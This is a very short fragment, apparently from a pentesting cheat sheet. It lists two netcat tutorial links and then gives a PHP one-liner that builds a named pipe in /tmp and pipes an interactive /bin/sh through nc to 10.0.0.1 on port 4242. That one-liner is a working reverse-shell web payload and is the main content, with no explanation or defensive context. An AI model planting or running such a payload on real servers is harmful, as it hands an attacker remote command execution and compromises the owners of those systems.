* https://linuxize.com/post/netcat-nc-command-with-examples/
* https://nakkaya.com/2009/04/15/using-netcat-for-file-transfers/

```
<?php system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4242 >/tmp/f');?>
```